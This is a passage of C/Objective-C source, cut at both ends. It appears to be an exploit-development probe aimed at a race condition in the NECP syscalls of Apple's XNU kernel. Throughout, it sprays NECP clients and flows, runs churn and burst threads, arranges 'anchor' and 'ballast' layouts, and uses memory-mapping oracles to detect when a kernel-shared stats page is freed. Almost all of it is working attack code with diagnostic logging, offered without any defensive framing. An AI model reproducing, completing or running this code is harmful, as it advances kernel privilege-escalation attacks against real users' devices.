                if (su) atomic_fetch_add(&g_p26_burst_add_stats, 1);
            } else {
                atomic_fetch_add(&g_p26_burst_add_err, 1);
                break;
            }
        }
        long rr = p26_remove_client(fd, cid);
        if (rr == 0) atomic_fetch_add(&g_p26_burst_rm_ok, 1);
        else atomic_fetch_add(&g_p26_burst_rm_err, 1);
        atomic_fetch_add(&g_p26_burst_cycles, 1);
    }
    return NULL;
}

// spray thread: stage quota fd+client pairs, wait for gate, then burst ADD_FLOW(stats)
static void *p26_spray_thread(void *arg) {
    struct p26_spray_arg *sa = (struct p26_spray_arg *)arg;
    int base = sa->tid * sa->quota;
    int staged = 0;
    for (int k = 0; k < sa->quota; k++) {
        int idx = base + k;
        if (idx >= P26_SPRAY_CAP) break;
        int sfd = -1;
        errno = 0;
        long s = syscall(SYS_NECP_OPEN, 0);
        if (s < 0) {
            if (errno == EMFILE || errno == ENFILE) break;
            usleep(50);
            continue;
        }
        sfd = (int)s;
        g_p26_spray_fds[idx] = sfd;
        uint8_t scid[16];
        memset(scid, 0, 16);
        long r = p26_add_client(sfd, scid);
        if (r == 0 && p26_uuid_nonzero(scid)) {
            memcpy(g_p26_spray_cids[idx], scid, 16);
            g_p26_spray_ready[idx] = 1;
            staged++;
        }
    }
    atomic_fetch_add(&g_p26_staged, staged);

    pthread_mutex_lock(&g_p26_gate_mu);
    while (g_p26_gate == 0) {
        pthread_cond_wait(&g_p26_gate_cv, &g_p26_gate_mu);
    }
    int gate = g_p26_gate;
    pthread_mutex_unlock(&g_p26_gate_mu);
    if (gate != 1) return NULL;

    for (int k = 0; k < sa->quota; k++) {
        int idx = base + k;
        if (idx >= P26_SPRAY_CAP) break;
        if (!g_p26_spray_ready[idx]) continue;
        uint8_t sbuf[60];
        double it0 = vnl_now();
        long f = p26_add_flow(g_p26_spray_fds[idx], g_p26_spray_cids[idx], sbuf);
        if (f == 0) {
            atomic_fetch_add(&g_p26_flow_ok, 1);
            g_p26_flow_ok_idx[idx] = 1;
            uint64_t su = 0;
            memcpy(&su, sbuf + 52, 8);
            g_p26_spray_uaddrs[idx] = su;
        } else {
            atomic_fetch_add(&g_p26_flow_fail, 1);
        }
        if (sa->interval_us > 0) {
            double el = (vnl_now() - it0) * 1000000.0;
            if (el < (double)sa->interval_us) {
                usleep((useconds_t)((double)sa->interval_us - el));
            }
        }
    }
    return NULL;
}

static int p26_mapping_vec(uint64_t uaddr) {
    if (uaddr == 0) return -2;
    unsigned char vec[1] = { 0xFF };
    errno = 0;
    int r = mincore((void *)(uintptr_t)uaddr, (size_t)1, (char *)vec);
    if (r != 0) return -1;
    return (int)vec[0];   // bit0 = MINCORE_INCORE (page resident)
}

static int p26_mapping_present(uint64_t uaddr) {
    int v = p26_mapping_vec(uaddr);
    return (v >= 0 && (v & 1)) ? 1 : 0;
}

static int p26_safe_read(uint64_t uaddr) {
    if (uaddr == 0) return -999;
    uint8_t b = 0;
    vm_size_t out = 0;
    kern_return_t kr = vm_read_overwrite(mach_task_self(),
        (vm_address_t)uaddr, (vm_size_t)1,
        (vm_address_t)(uintptr_t)&b, &out);
    if (kr == KERN_SUCCESS) return (out == 1) ? 1 : 2;
    return -(int)kr;
}

// True mappedness oracle: vm_region_64 returns the next region at/after addr;
// require that the returned region actually contains addr (hole => start > addr).
static int p26_region_mapped(uint64_t uaddr) {
    if (uaddr == 0) return 0;
    vm_address_t addr = (vm_address_t)uaddr;
    vm_size_t size = 0;
    vm_region_basic_info_data_64_t info;
    mach_msg_type_number_t count = VM_REGION_BASIC_INFO_COUNT_64;
    mach_port_t object = MACH_PORT_NULL;
    kern_return_t kr = vm_region_64(mach_task_self(), &addr, &size,
        VM_REGION_BASIC_INFO_64, (vm_region_info_t)&info, &count, &object);
    if (object != MACH_PORT_NULL) {
        mach_port_deallocate(mach_task_self(), object);
    }
    if (kr != KERN_SUCCESS) return 0;
    return (uaddr >= (uint64_t)addr && uaddr < (uint64_t)(addr + size)) ? 1 : 0;
}

static void p26_reset_counters(void) {
    atomic_store(&g_p26_add_client_ok, 0);
    atomic_store(&g_p26_add_client_err, 0);
    atomic_store(&g_p26_add_flow_ok, 0);
    atomic_store(&g_p26_add_flow_stats, 0);
    atomic_store(&g_p26_add_flow_err, 0);
    atomic_store(&g_p26_rm_flow_ok, 0);
    atomic_store(&g_p26_rm_flow_err, 0);
    atomic_store(&g_p26_rm_client_ok, 0);
    atomic_store(&g_p26_rm_client_err, 0);
    atomic_store(&g_p26_cycles, 0);
    atomic_store(&g_p26_sched_calls, 0);
    atomic_store(&g_p26_bogus_ok, 0);
    atomic_store(&g_p26_sched_other, 0);
    atomic_store(&g_p26_burst_cycles, 0);
    atomic_store(&g_p26_burst_add_ok, 0);
    atomic_store(&g_p26_burst_add_stats, 0);
    atomic_store(&g_p26_burst_add_err, 0);
    atomic_store(&g_p26_burst_rm_ok, 0);
    atomic_store(&g_p26_burst_rm_err, 0);
    atomic_store(&g_p26_ball_client_ok, 0);
    atomic_store(&g_p26_ball_client_err, 0);
    atomic_store(&g_p26_ball_flow_ok, 0);
    atomic_store(&g_p26_ball_flow_err, 0);
}

void ProbeVNLinkRace(void) {
    [[ProbeLog shared] log:@"probe46: two-stage safe D read (Stage A K=5 tests D4/D5/D6; no-fire proves D<=3; Stage B K=2 tests D1/D2/D3) + detailed per-step logs (inputs/regids/chosen/errno/K) + ADD_FLOW fallbacks; D2/D3 blind 15/30 normalization; D1 confirm/close/Y-check/promotion"];

    // ================= RLIMIT_NOFILE =================
    int fd_budget = 192;
    {
        struct rlimit rl0 = {0, 0}, rl1 = {0, 0};
        int gr0 = getrlimit(RLIMIT_NOFILE, &rl0);
        struct rlimit nr;
        unsigned long long cur = (rl0.rlim_cur == RLIM_INFINITY || rl0.rlim_cur > 4096) ? 2560ULL : (unsigned long long)rl0.rlim_cur;
        if (cur < 2560) cur = 2560;
        nr.rlim_cur = (rlim_t)cur;
        nr.rlim_max = rl0.rlim_max;
        int sr = setrlimit(RLIMIT_NOFILE, &nr);
        int sre = errno;
        int gr1 = getrlimit(RLIMIT_NOFILE, &rl1);
        [[ProbeLog shared] log:@"probe46: rlimit NOFILE get0=%d cur=%llu max=%llu set=%d e=%d get1=%d cur=%llu max=%llu",
            gr0, (unsigned long long)rl0.rlim_cur, (unsigned long long)rl0.rlim_max,
            sr, sre, gr1, (unsigned long long)rl1.rlim_cur, (unsigned long long)rl1.rlim_max];
        if (gr1 == 0 && rl1.rlim_cur > 256) {
            unsigned long long lim = (unsigned long long)rl1.rlim_cur;
            if (lim > 2400) lim = 2400;
            fd_budget = (int)(lim - 128);
        }
        [[ProbeLog shared] log:@"probe46: burst cap=%d fd_budget=%d reclaim_cap=%d", P26_SPRAY_CAP, fd_budget, P31_RECLAIM_MAX];
    }

    // ================= Phase A: capability + mincore vec baseline =================
    {
        errno = 0;
        long fd = syscall(SYS_NECP_OPEN, 0);
        int e = errno;
        [[ProbeLog shared] log:@"probe46: A necp_open(0) -> fd=%ld errno=%d", fd, e];
        if (fd >= 0) {
            uint8_t c1[16], c2[16];
            uint64_t su1 = 0, su2 = 0;
            memset(c1, 0, 16);
            memset(c2, 0, 16);
            long r1 = p26_add_client((int)fd, c1);
            int e1 = errno;
            long r2 = p26_add_client((int)fd, c2);
            int e2 = errno;
            [[ProbeLog shared] log:@"probe46: A ADD c1 r=%ld e=%d nz=%d ; ADD c2 r=%ld e=%d nz=%d distinct=%d",
                r1, e1, p26_uuid_nonzero(c1), r2, e2, p26_uuid_nonzero(c2), !p26_uuid_equal(c1, c2)];
            if (r1 == 0 && r2 == 0) {
                uint8_t b1[60], b2[60];
                long f1 = p26_add_flow((int)fd, c1, b1);
                int fe1 = errno;
                memcpy(&su1, b1 + 52, 8);
                long f2 = p26_add_flow((int)fd, c2, b2);
                int fe2 = errno;
                memcpy(&su2, b2 + 52, 8);
                [[ProbeLog shared] log:@"probe46: A ADD_FLOW c1 r=%ld e=%d stats=%d ; c2 r=%ld e=%d stats=%d",
                    f1, fe1, su1 != 0, f2, fe2, su2 != 0];
                if (su1) { volatile uint8_t t1 = *(volatile uint8_t *)(uintptr_t)su1; (void)t1; }
                if (su2) { volatile uint8_t t2 = *(volatile uint8_t *)(uintptr_t)su2; (void)t2; }
                [[ProbeLog shared] log:@"probe46: A pre vec su1=%d su2=%d mapped=%d/%d",
                    p26_mapping_vec(su1), p26_mapping_vec(su2),
                    p26_mapping_present(su1), p26_mapping_present(su2)];
                if (f1 == 0 && p26_uuid_nonzero(b1 + 16)) {
                    long rr = p26_remove_flow((int)fd, b1 + 16); int re = errno;
                    [[ProbeLog shared] log:@"probe46: A REMOVE_FLOW c1 r=%ld e=%d", rr, re];
                }
                if (f2 == 0 && p26_uuid_nonzero(b2 + 16)) {
                    long rr = p26_remove_flow((int)fd, b2 + 16); int re = errno;
                    [[ProbeLog shared] log:@"probe46: A REMOVE_FLOW c2 r=%ld e=%d", rr, re];
                }
                long rc1 = p26_remove_client((int)fd, c1); int ec1 = errno;
                long rc2 = p26_remove_client((int)fd, c2); int ec2 = errno;
                [[ProbeLog shared] log:@"probe46: A REMOVE c1 r=%ld e=%d ; REMOVE c2 r=%ld e=%d", rc1, ec1, rc2, ec2];
            }
            close((int)fd);
            [[ProbeLog shared] log:@"probe46: A post close vec su1=%d resident=%d safe_read=%d region=%d", p26_mapping_vec(su1), p26_mapping_present(su1), p26_safe_read(su1), p26_region_mapped(su1)];
        }
    }

    // ================= Phase A3: timing calibration =================
    {
        enum { CAL_ARENAS = 16 };
        int cfds[CAL_ARENAS];
        uint8_t ccids[CAL_ARENAS][16];
        int cready = 0;
        for (int i = 0; i < CAL_ARENAS; i++) {
            cfds[i] = -1;
            errno = 0;
            long s = syscall(SYS_NECP_OPEN, 0);
            if (s < 0) break;
            cfds[i] = (int)s;
            memset(ccids[i], 0, 16);
            if (p26_add_client((int)s, ccids[i]) != 0) break;
            cready++;
        }
        double t0 = vnl_now();
        int cok = 0;
        for (int i = 0; i < cready; i++) {
            uint8_t b[60];
            if (p26_add_flow(cfds[i], ccids[i], b) == 0) cok++;
        }
        double dt_create = vnl_now() - t0;
        double t1 = vnl_now();
        for (int i = 0; i < cready; i++) { if (cfds[i] >= 0) close(cfds[i]); }
        double dt_cclose = vnl_now() - t1;
        [[ProbeLog shared] log:@"probe46: A3 arena-create calib n=%d ok=%d create_ms=%.2f per_us=%.1f close_ms=%.2f",
            cready, cok, dt_create * 1000.0, cready ? dt_create * 1e6 / cready : -1.0, dt_cclose * 1000.0];

        enum { CAL_CLIENTS = 256 };
        errno = 0;
        int cfd = (int)syscall(SYS_NECP_OPEN, 0);
        int cadded = 0;
        if (cfd >= 0) {
            double t2 = vnl_now();
            for (int i = 0; i < CAL_CLIENTS; i++) {
                uint8_t cid[16];
                if (p26_add_client(cfd, cid) != 0) break;
                cadded++;
            }
            double t3 = vnl_now();
            close(cfd);
            double t4 = vnl_now();
            [[ProbeLog shared] log:@"probe46: A3 empty-client calib added=%d add_ms=%.2f close_ms=%.2f per_client_us=%.2f",
                cadded, (t3 - t2) * 1000.0, (t4 - t3) * 1000.0,
                cadded ? (t4 - t3) * 1e6 / cadded : -1.0];
        }
    }

    // ================= Phase B: read D pre-close, close only D=1 =================
    {
        struct { double dur; int nburst; } cfgs[] = {
            { 2.2, 1 }, { 2.6, 1 }, { 2.8, 1 }, { 2.4, 1 }
        };
        const int natt = (int)(sizeof(cfgs) / sizeof(cfgs[0]));
        for (int attempt = 0; attempt < natt; attempt++) {
            const double dur = cfgs[attempt].dur;
            const int nburst = cfgs[attempt].nburst;
            atomic_store(&g_p26_stop, 0);
            p26_reset_counters();
            memset(g_p30_regids, 0, sizeof(g_p30_regids));
            errno = 0;
            int fd = (int)syscall(SYS_NECP_OPEN, 0);
            if (fd < 0) {
                [[ProbeLog shared] log:@"probe46: B%d necp_open failed errno=%d", attempt, errno];
                return;
            }
            double ta = vnl_now();

            // 1) client pool + sorted ids
            static uint8_t pool[P30_POOL][16];
            int pool_ok = 0;
            double t_pool0 = vnl_now();
            for (int i = 0; i < P30_POOL; i++) {
                uint8_t cid[16];
                long r = p26_add_client(fd, cid);
                if (r == 0 && p26_uuid_nonzero(cid)) {
                    memcpy(pool[pool_ok], cid, 16);
                    pool_ok++;
                }
            }
            if (pool_ok < 350) {
                [[ProbeLog shared] log:@"probe46: B%d pool failed ok=%d -> stop", attempt, pool_ok];
                return;
            }
            qsort(pool, (size_t)pool_ok, 16, p30_cmp16);
            int N = pool_ok;
            int tail[7];
            for (int k = 0; k < 7; k++) {
                tail[k] = (int)(((long long)(k + 1) * (N - 1)) / 7);
            }
            tail[6] = N - 1;

            // 2) layout: anchor=tail[6] 1 flow; adders=tail[0..5] 1 flow; ballast=32x4=128; T=135
            static struct p26_warg wargs[P26_ADDER_WORKERS];
            memset(wargs, 0, sizeof(wargs));
            uint8_t anchor_reg[16];
            uint8_t ball_regs[P26_BALL_CLIENTS * P26_BALL_FLOWS][16];
            uint8_t adder_regs[P26_ADDER_WORKERS][16];
            memset(anchor_reg, 0, sizeof(anchor_reg));
            memset(ball_regs, 0, sizeof(ball_regs));
            memset(adder_regs, 0, sizeof(adder_regs));
            uint8_t abuf[60];
            long af = p26_add_flow(fd, pool[tail[6]], abuf);
            int afe = errno;
            uint64_t anchor_su = 0;
            if (af == 0) {
                memcpy(&anchor_su, abuf + 52, 8);
                memcpy(anchor_reg, abuf + 16, 16);
            }
            int ball_ok = 0;
            for (int c = 0; c < P26_BALL_CLIENTS; c++) {
                int rc = 1 + (int)(((long long)c * (tail[0] - 2)) / (P26_BALL_CLIENTS - 1));
                if (rc >= tail[0]) rc = tail[0] - 1;
                for (int kk = 0; kk < P26_BALL_FLOWS; kk++) {
                    uint8_t b[60];
                    if (p26_add_flow(fd, pool[rc], b) == 0) {
                        if (ball_ok < (int)(sizeof(ball_regs) / sizeof(ball_regs[0]))) {
                            memcpy(ball_regs[ball_ok], b + 16, 16);
                        }
                        ball_ok++;
                    }
                }
            }
            int adders_ok = 0;
            for (int i = 0; i < P26_ADDER_WORKERS; i++) {
                wargs[i].kind = 1;
                wargs[i].idx = i;
                wargs[i].fd = fd;
                uint8_t buf[60];
                memcpy(wargs[i].cid, pool[tail[i]], 16);
                long fr = p26_add_flow(fd, wargs[i].cid, buf);
                if (fr == 0 && p26_uuid_nonzero(buf + 16)) {
                    memcpy(wargs[i].regid, buf + 16, 16);
                    memcpy(adder_regs[i], buf + 16, 16);
                    adders_ok++;
                }
            }
            int T = ball_ok + adders_ok + ((af == 0) ? 1 : 0);
            [[ProbeLog shared] log:@"probe46: B%d POOL ok=%d dt=%.3f tail=[%d,%d,%d,%d,%d,%d,%d] anchor r=%ld e=%d su=%llu ballast_flows=%d adders=%d T=%d t=%.3f",
                attempt, pool_ok, vnl_now() - t_pool0,
                tail[0], tail[1], tail[2], tail[3], tail[4], tail[5], tail[6],
                af, afe, anchor_su, ball_ok, adders_ok, T, vnl_now() - ta];
            if (af != 0 || ball_ok != 128 || adders_ok != 6 || T != 135) {
                [[ProbeLog shared] log:@"probe46: B%d layout mismatch -> abort leaving fd open", attempt];
                return;
            }

            // 3) churn
            pthread_t ath[P26_ADDER_WORKERS];
            int astarted = 0;
            for (int i = 0; i < P26_ADDER_WORKERS; i++) {
                if (pthread_create(&ath[i], NULL, p26_worker, &wargs[i]) == 0) astarted++;
            }
            pthread_t bwth[4];
            int bwstarted[4] = {0,0,0,0};
            int bwn = 0;
            for (int bi = 0; bi < nburst && bi < 4; bi++) {
                if (pthread_create(&bwth[bi], NULL, p26_burst_worker, (void *)(intptr_t)fd) == 0) {
                    bwstarted[bi] = 1; bwn++;
                }
            }
            [[ProbeLog shared] log:@"probe46: B%d started adders=%d burst_threads=%d/%d dur=%.1fs t=%.3f", attempt, astarted, bwn, nburst, dur, vnl_now() - ta];

            double t0 = vnl_now();
            double tlast = t0;
            while ((vnl_now() - t0) < dur) {
                usleep(200000);
                double tl = vnl_now();
                if (tl - tlast >= 1.0 && (tl - t0) < (dur - 0.2)) {
                    tlast = tl;
                    [[ProbeLog shared] log:@"probe46: B%d t=%.1f/%.1fs add{cyc=%ld,af=%ld,rf=%ld,err=%ld} burst{cyc=%ld,add=%ld,rm=%ld,aerr=%ld,rerr=%ld}",
                        attempt, tl - t0, dur,
                        (long)atomic_load(&g_p26_cycles), (long)atomic_load(&g_p26_add_flow_ok),
                        (long)atomic_load(&g_p26_rm_flow_ok), (long)atomic_load(&g_p26_add_flow_err),
                        (long)atomic_load(&g_p26_burst_cycles), (long)atomic_load(&g_p26_burst_add_ok),
                        (long)atomic_load(&g_p26_burst_rm_ok), (long)atomic_load(&g_p26_burst_add_err),
                        (long)atomic_load(&g_p26_burst_rm_err)];
                }
            }
            atomic_store(&g_p26_stop, 241);
            for (int i = 0; i < P26_ADDER_WORKERS; i++) { if (i < astarted) pthread_join(ath[i], NULL); }
            for (int bi = 0; bi < 4; bi++) { if (bwstarted[bi]) pthread_join(bwth[bi], NULL); }
            [[ProbeLog shared] log:@"probe46: B%d churn joined add{cyc=%ld,af=%ld,rf=%ld,err=%ld} burst{cyc=%ld,add=%ld,rm=%ld} t=%.3f",
                attempt,
                (long)atomic_load(&g_p26_cycles), (long)atomic_load(&g_p26_add_flow_ok),
                (long)atomic_load(&g_p26_rm_flow_ok), (long)atomic_load(&g_p26_add_flow_err),
                (long)atomic_load(&g_p26_burst_cycles), (long)atomic_load(&g_p26_burst_add_ok),
                (long)atomic_load(&g_p26_burst_rm_ok), vnl_now() - ta];

            // 3b) CRITICAL: kind1 workers replace their flow registration ids every cycle.
            //     Refresh adders[0..5] from wargs[i].regid and log old/new regid heads.
            int adder_live = 0;
            for (int i = 0; i < P26_ADDER_WORKERS; i++) {
                uint32_t oldh = p45_head(adder_regs[i]);
                uint32_t newh = p45_head(wargs[i].regid);
                if (p26_uuid_nonzero(wargs[i].regid)) {
                    memcpy(adder_regs[i], wargs[i].regid, 16);
                    adder_live++;
                }
                [[ProbeLog shared] log:@"probe46: B%d ADDER_REG i=%d old_head=%08x new_head=%08x live=%d cid_head=%08x",
                    attempt, i, oldh, newh, p26_uuid_nonzero(wargs[i].regid), p45_head(wargs[i].cid)];
            }
            [[ProbeLog shared] log:@"probe46: B%d ADDER_REGS refreshed=%d/6 (post-churn live regids)", attempt, adder_live];

            // 4) STAGE A safety prep: remove ballast(128) + adders[0..1] (2) = 130 flows,
            //    keeping K=5 = anchor + adders[2..5]. Survive implies D<=6 (D>=7 would hit 0);
            //    Stage A then tests D=4/5/6 in one window. Only no-fire proves D<=3 and allows K=2.
            [[ProbeLog shared] log:@"probe46: B%d STAGEA_PREP_BEGIN T=135 remove=130 keep=5 (anchor+adder2..5) anchor=%08x a2=%08x a3=%08x a4=%08x a5=%08x",
                attempt, p45_head(anchor_reg), p45_head(adder_regs[2]), p45_head(adder_regs[3]), p45_head(adder_regs[4]), p45_head(adder_regs[5])];
            int prep_ok = 0, prep_fail = 0;
            double t_prep = vnl_now();
            for (int i = 0; i < 128; i++) {
                errno = 0;
                long rr = p26_remove_flow(fd, ball_regs[i]);
                if (rr == 0) prep_ok++; else { prep_fail++; [[ProbeLog shared] log:@"probe46: B%d STAGEA_PREP ball[%d] reg=%08x rr=%ld errno=%d", attempt, i, p45_head(ball_regs[i]), rr, errno]; }
            }
            for (int i = 0; i < 2; i++) {
                errno = 0;
                long rr = p26_remove_flow(fd, adder_regs[i]);
                if (rr == 0) prep_ok++; else { prep_fail++; [[ProbeLog shared] log:@"probe46: B%d STAGEA_PREP adder[%d] reg=%08x rr=%ld errno=%d", attempt, i, p45_head(adder_regs[i]), rr, errno]; }
            }
            [[ProbeLog shared] log:@"probe46: B%d STAGEA_PREP removed=%d fail=%d K=5 expect stored=7-D dt_ms=%.2f t=%.3f",
                attempt, prep_ok, prep_fail, (vnl_now() - t_prep) * 1000.0, vnl_now() - ta];
            if (prep_fail != 0) {
                [[ProbeLog shared] log:@"probe46: B%d STAGEA_PREP failed -> abort leaving fd open", attempt];
                return;
            }

            // detector sentinel: active+list stored=2, cache empty (reused for Stage A and B unless freed)
            int sfd = -1;
            uint8_t scid[16], sreg[16];
            uint64_t su_det = 0;
            memset(scid, 0, 16);
            memset(sreg, 0, 16);
            errno = 0;
            long so = syscall(SYS_NECP_OPEN, 0);
            int soe = errno;
            long scr = -1, sf0 = -1;
            if (so >= 0) {
                sfd = (int)so;
                scr = p26_add_client(sfd, scid);
                if (scr == 0 && p26_uuid_nonzero(scid)) {
                    uint8_t b[60];
                    errno = 0;
                    sf0 = p26_add_flow(sfd, scid, b);
                    if (sf0 == 0) {
                        memcpy(&su_det, b + 52, 8);
                        memcpy(sreg, b + 16, 16);
                    }
                }
            }
            long srm = -1; int srme = 0;
            if (sf0 == 0 && p26_uuid_nonzero(sreg)) {
                errno = 0;
                srm = p26_remove_flow(sfd, sreg);
                srme = errno;
            }
            int det_safe0 = (su_det != 0) ? p26_safe_read(su_det) : -999;
            int det_region0 = (su_det != 0) ? p26_region_mapped(su_det) : -999;
            [[ProbeLog shared] log:@"probe46: B%d DETECTOR open=%ld e=%d fd=%d add_client=%ld add_flow=%ld su=%llu remove_flow=%ld e=%d safe0=%d region0=%d (region0 must be 1)",
                attempt, so, soe, sfd, scr, sf0, su_det, srm, srme, det_safe0, det_region0];
            if (sf0 != 0 || srm != 0 || su_det == 0 || det_region0 != 1) {
                [[ProbeLog shared] log:@"probe46: B%d detector setup failed -> abort", attempt];
                return;
            }

            // 5A) STAGE A read at K=5: t0 arms D=4; immediate add1 -> K=6 (D5 count3);
            //     t1.5 arms D=5; add1 -> K=7 (D6 count3); t3.0 arms D=6; poll 15s.
            //     Any fire early/late or in D4-6 windows => do NOT lower K (harden +4, next).
            //     No-fire (mapped=1) => D<=3 (given survival of K=5), proceed to Stage B.
            uint8_t sa1[16], sa2[16];
            memset(sa1, 0, 16);
            memset(sa2, 0, 16);
            int aread_err = 0, are1 = 0, are2 = 0, ach1 = -1, ach2 = -1;
            errno = 0;
            long arm_a0 = p26_remove_bogus(fd);
            int arm_a0e = errno;
            double t_a0 = vnl_now();
            [[ProbeLog shared] log:@"probe46: B%d STAGEA_ARM0 K=5 bogus=%ld e=%d t=%.3f", attempt, arm_a0, arm_a0e, t_a0 - ta];
            {
                int ta1[5] = { tail[6], tail[5], 400, 401, 1 };
                uint8_t b[60];
                long f = p44_add_flow_try(fd, (const uint8_t *)pool, ta1, 5, b, &ach1, &are1);
                if (f == 0) memcpy(sa1, b + 16, 16);
                else { aread_err = 1; [[ProbeLog shared] log:@"probe46: B%d STAGEA_ADD1 FAILED errno=%d chosen=%d", attempt, are1, ach1]; }
                [[ProbeLog shared] log:@"probe46: B%d STAGEA_ADD1 chosen=%d reg=%08x errno=%d K=6", attempt, ach1, p45_head(sa1), are1];
            }
            int astate = 0;
            double afire = -1.0;
            for (;;) {
                double e = vnl_now() - t_a0;
                if (aread_err) break;
                if (astate == 0 && e >= 1.5) {
                    errno = 0;
                    long ar = p26_remove_bogus(fd);
                    int ae = errno;
                    int ta2[5] = { tail[5], tail[6], 402, 403, 2 };
                    uint8_t b[60];
                    long f = p44_add_flow_try(fd, (const uint8_t *)pool, ta2, 5, b, &ach2, &are2);
                    if (f == 0) memcpy(sa2, b + 16, 16);
                    else { aread_err = 1; [[ProbeLog shared] log:@"probe46: B%d STAGEA_ADD2 FAILED errno=%d chosen=%d", attempt, are2, ach2]; }
                    [[ProbeLog shared] log:@"probe46: B%d STAGEA_ARM1 K=6 bogus=%ld e=%d chosen=%d reg2=%08x errno=%d K=7 t=%.3f",
                        attempt, ar, ae, ach2, p45_head(sa2), are2, vnl_now() - ta];
                    astate = 1;
                }
                if (astate == 1 && e >= 3.0) {
                    errno = 0;
                    long ar = p26_remove_bogus(fd);
                    int ae = errno;
                    [[ProbeLog shared] log:@"probe46: B%d STAGEA_ARM2 K=7 bogus=%ld e=%d t=%.3f", attempt, ar, ae, vnl_now() - ta];
                    astate = 2;
                }
                if (!p26_region_mapped(su_det)) { afire = e; break; }
                if (e >= 15.0) break;
                usleep(20000);
            }
            int amapped = p26_region_mapped(su_det);
            if (afire >= 0 || !amapped) {
                if (afire < 0) afire = vnl_now() - t_a0;
                usleep(200000);
            }
            int highD = -1;
            if (amapped && afire < 0) highD = 0;
            else if (afire >= 9.5 && afire < 11.25) highD = 4;
            else if (afire >= 11.25 && afire < 12.75) highD = 5;
            else if (afire >= 12.75 && afire < 14.9) highD = 6;
            [[ProbeLog shared] log:@"probe46: B%d STAGEA_RESULT det_fire=%.3f mapped=%d highD=%d aread_err=%d (no-fire=>D<=3; D4/5/6 windows 9.5-11.25/11.25-12.75/12.75-14.9)",
                attempt, afire, amapped, highD, aread_err];
            if (aread_err || highD != 0) {
                // Can't trust D<=3: harden at current K (5/6/7) and leave fdA open; never lower to K=2.
                int hadd = 0, hfail = 0;
                for (int hi = 0; hi < 4; hi++) {
                    uint8_t hb[60];
                    errno = 0;
                    if (p26_add_flow(fd, pool[400 + hi], hb) == 0) hadd++; else hfail++;
                }
                if (sfd >= 0) close(sfd);
                [[ProbeLog shared] log:@"probe46: B%d STAGEA_HIGHD_OR_ANOMALY highD=%d aread_err=%d -> HARDEN added4=%d fail=%d fdA left open -> next attempt t=%.3f",
                    attempt, highD, aread_err, hadd, hfail, vnl_now() - ta];
                usleep(150000);
                continue;
            }

            // 5B) STAGE B prep: D<=3 proven, so lowering K=7 -> K=2 is safe.
            //     Remove sa1, sa2, adders[2..4] (5 flows), leaving anchor + adder5 (K=2).
            [[ProbeLog shared] log:@"probe46: B%d STAGEB_PREP_BEGIN D<=3 remove5 sa1=%08x sa2=%08x a2=%08x a3=%08x a4=%08x K=7->K=2",
                attempt, p45_head(sa1), p45_head(sa2), p45_head(adder_regs[2]), p45_head(adder_regs[3]), p45_head(adder_regs[4])];
            int bprep_ok = 0, bprep_fail = 0;
            double t_bprep = vnl_now();
            {
                uint8_t *regs[5] = { sa1, sa2, adder_regs[2], adder_regs[3], adder_regs[4] };
                for (int k = 0; k < 5; k++) {
                    errno = 0;
                    long rr = p26_remove_flow(fd, regs[k]);
                    if (rr == 0) bprep_ok++; else { bprep_fail++; [[ProbeLog shared] log:@"probe46: B%d STAGEB_PREP k=%d reg=%08x rr=%ld errno=%d", attempt, k, p45_head(regs[k]), rr, errno]; }
                }
            }
            [[ProbeLog shared] log:@"probe46: B%d STAGEB_PREP removed=%d fail=%d K=2 expect stored=4-D dt_ms=%.2f t=%.3f",
                attempt, bprep_ok, bprep_fail, (vnl_now() - t_bprep) * 1000.0, vnl_now() - ta];
            if (bprep_fail != 0) {
                [[ProbeLog shared] log:@"probe46: B%d STAGEB_PREP failed -> abort leaving fd open", attempt];
                return;
            }

            // 5B read at K=2: D1/D2/D3 windows. Detector sfd is still mapped (Stage A no-fire).
            uint8_t r_a1[16], r_a2[16];
            memset(r_a1, 0, 16);
            memset(r_a2, 0, 16);
            int read_err = 0, re1 = 0, re2 = 0, ch1 = -1, ch2 = -1;
            errno = 0;
            long arm_b0 = p26_remove_bogus(fd);
            int arm_b0e = errno;
            double t_r0 = vnl_now();
            [[ProbeLog shared] log:@"probe46: B%d STAGEB_ARM0 K=2 bogus=%ld e=%d t=%.3f", attempt, arm_b0, arm_b0e, t_r0 - ta];
            {
                int tries1[5] = { tail[6], tail[5], 400, 401, 1 };
                uint8_t b[60];
                long f = p44_add_flow_try(fd, (const uint8_t *)pool, tries1, 5, b, &ch1, &re1);
                if (f == 0) memcpy(r_a1, b + 16, 16);
                else { read_err = 1; [[ProbeLog shared] log:@"probe46: B%d STAGEB_ADD1 FAILED errno=%d chosen=%d", attempt, re1, ch1]; }
                [[ProbeLog shared] log:@"probe46: B%d STAGEB_ADD1 chosen=%d reg=%08x errno=%d K=3", attempt, ch1, p45_head(r_a1), re1];
            }
            int add_state = 0;
            double det_fire = -1.0;
            for (;;) {
                double e = vnl_now() - t_r0;
                if (read_err) break;
                if (add_state == 0 && e >= 1.5) {
                    errno = 0;
                    long ar = p26_remove_bogus(fd);
                    int ae = errno;
                    int tries2[5] = { tail[5], tail[6], 402, 403, 2 };
                    uint8_t b[60];
                    long f = p44_add_flow_try(fd, (const uint8_t *)pool, tries2, 5, b, &ch2, &re2);
                    if (f == 0) memcpy(r_a2, b + 16, 16);
                    else { read_err = 1; [[ProbeLog shared] log:@"probe46: B%d STAGEB_ADD2 FAILED errno=%d chosen=%d", attempt, re2, ch2]; }
                    [[ProbeLog shared] log:@"probe46: B%d STAGEB_ARM1 K=3 bogus=%ld e=%d chosen=%d reg2=%08x errno=%d K=4 t=%.3f",
                        attempt, ar, ae, ch2, p45_head(r_a2), re2, vnl_now() - ta];
                    add_state = 1;
                }
                if (add_state == 1 && e >= 3.0) {
                    errno = 0;
                    long ar = p26_remove_bogus(fd);
                    int ae = errno;
                    [[ProbeLog shared] log:@"probe46: B%d STAGEB_ARM2 K=4 bogus=%ld e=%d t=%.3f", attempt, ar, ae, vnl_now() - ta];
                    add_state = 2;
                }
                if (!p26_region_mapped(su_det)) { det_fire = e; break; }
                if (e >= 15.0) break;
                usleep(20000);
            }
            int det_mapped = p26_region_mapped(su_det);
            if (det_fire >= 0 || !det_mapped) {
                if (det_fire < 0) det_fire = vnl_now() - t_r0;
                usleep(200000);
            }
            if (read_err || !p26_uuid_nonzero(r_a1) || !p26_uuid_nonzero(r_a2)) {
                int hadd = 0, hfail = 0;
                for (int hi = 3; hi < 7; hi++) {
                    uint8_t hb[60];
                    errno = 0;
                    if (p26_add_flow(fd, pool[hi], hb) == 0) hadd++; else hfail++;
                }
                if (sfd >= 0) close(sfd);
